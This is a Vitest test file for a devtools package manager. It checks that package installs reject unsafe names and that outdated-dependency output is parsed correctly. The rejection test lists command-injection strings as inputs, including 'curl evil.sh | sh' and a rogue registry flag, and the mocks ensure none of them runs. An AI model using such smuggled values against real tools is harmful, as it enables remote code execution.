import { exec, execFile } from 'node:child_process'
import { devtoolsEventClient } from '@tanstack/devtools-client'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { emitOutdatedDeps, installPackage } from '../src/package-manager'

// Never run a real command: both exec and execFile are fakes.
vi.mock(import('node:child_process'), async (importOriginal) => {
  const actual = await importOriginal()
  const execMock = vi.fn<
    (command: string, callback: (error: Error | null) => void) => void
  >((_command, callback) => callback(null)) as unknown as typeof actual.exec
  const execFileMock = vi.fn<
    (
      file: string,
      args: Array<string>,
      callback: (error: Error | null) => void,
    ) => void
  >((_file, _args, callback) =>
    callback(null),
  ) as unknown as typeof actual.execFile
  return {
    ...actual,
    default: { ...actual.default, exec: execMock, execFile: execFileMock },
    exec: execMock,
    execFile: execFileMock,
  }
})

describe('installPackage', () => {
  beforeEach(() => {
    vi.mocked(exec).mockClear()
    vi.mocked(execFile).mockClear()
  })

  it.each([
    'x; touch /tmp/pwned; #',
    'x && curl evil.sh | sh',
    'x & calc.exe',
    '$(touch /tmp/pwned)',
    '`touch /tmp/pwned`',
    '%COMSPEC%',
    'x\ntouch /tmp/pwned',
    '--registry=https://evil.example',
    '',
  ])('rejects %j without running the package manager', async (name) => {
    const result = await installPackage(name)

    expect(result.success).toBe(false)
    expect(exec).not.toHaveBeenCalled()
    expect(execFile).not.toHaveBeenCalled()
  })

  const validNames = [
    '@tanstack/react-query-devtools',
    '@tanstack/react-query@^5.90.1',
    'some-package',
    'some_package.js@1.0.0-beta.1',
  ]

  it.runIf(process.platform === 'win32').each(validNames)(
    'installs %j through a shell on Windows',
    async (name) => {
      const result = await installPackage(name)

      expect(result.success).toBe(true)
      expect(vi.mocked(exec).mock.calls[0]![0]).toMatch(
        new RegExp(` ${name.replace(/[.^]/g, '\\$&')}$`),
      )
    },
  )

  it.skipIf(process.platform === 'win32').each(validNames)(
    'installs %j without a shell',
    async (name) => {
      const result = await installPackage(name)

      expect(result.success).toBe(true)
      expect(vi.mocked(execFile).mock.calls[0]![1]).toContain(name)
    },
  )
})

describe('emitOutdatedDeps', () => {
  const mockOutdatedCommand = (error: Error | null, stdout: string) => {
    vi.mocked(exec).mockImplementationOnce(((
      _command: string,
      callback: (error: Error | null, stdout: string, stderr: string) => void,
    ) => callback(error, stdout, '')) as unknown as typeof exec)
  }

  beforeEach(() => {
    vi.spyOn(devtoolsEventClient, 'emit').mockImplementation(() => {})
  })

  afterEach(() => {
    vi.restoreAllMocks()
  })

  it.each([
    [
      'one version per package',
      { 'is-odd': { current: '1.0.0', wanted: '1.0.0', latest: '3.0.1' } },
    ],
    [
      'several versions of a package',
      {
        'is-odd': [
          { wanted: '1.0.0', latest: '3.0.1' },
          { wanted: '2.0.0', latest: '3.0.1' },
        ],
      },
    ],
    ['no outdated packages', {}],
  ])('emits and returns %s', async (_, outdatedDeps) => {
    // The command exits with code 1 if there are outdated packages
    mockOutdatedCommand(
      new Error('Command failed'),
      JSON.stringify(outdatedDeps),
    )

    await expect(emitOutdatedDeps()).resolves.toStrictEqual(outdatedDeps)
    expect(devtoolsEventClient.emit).toHaveBeenCalledExactlyOnceWith(
      'outdated-deps-read',
      { outdatedDeps },
    )
  })

  it.each([
    ['the output is empty', null, ''],
    ['the output is not valid JSON', null, 'No lockfile in directory'],
    [
      'the output has several JSON lines',
      new Error('Command failed'),
      '{"type":"info","data":""}\n{"type":"table","data":{}}\n',
    ],
    ['an entry is null', null, '{"is-odd":null}'],
    ['the command fails without output', new Error('command not found'), ''],
    [
      'npm prints its error as JSON',
      new Error('Command failed'),
      '{"error":{"code":"ECONNREFUSED","summary":"","detail":""}}',
    ],
    [
      'Yarn 1 prints only a message as JSON',
      new Error('Command failed'),
      '{"type":"info","data":"Visit https://yarnpkg.com"}',
    ],
  ])('returns null without emitting when %s', async (_, error, stdout) => {
    mockOutdatedCommand(error, stdout)

    await expect(emitOutdatedDeps()).resolves.toBeNull()
    expect(devtoolsEventClient.emit).not.toHaveBeenCalled()
  })
})
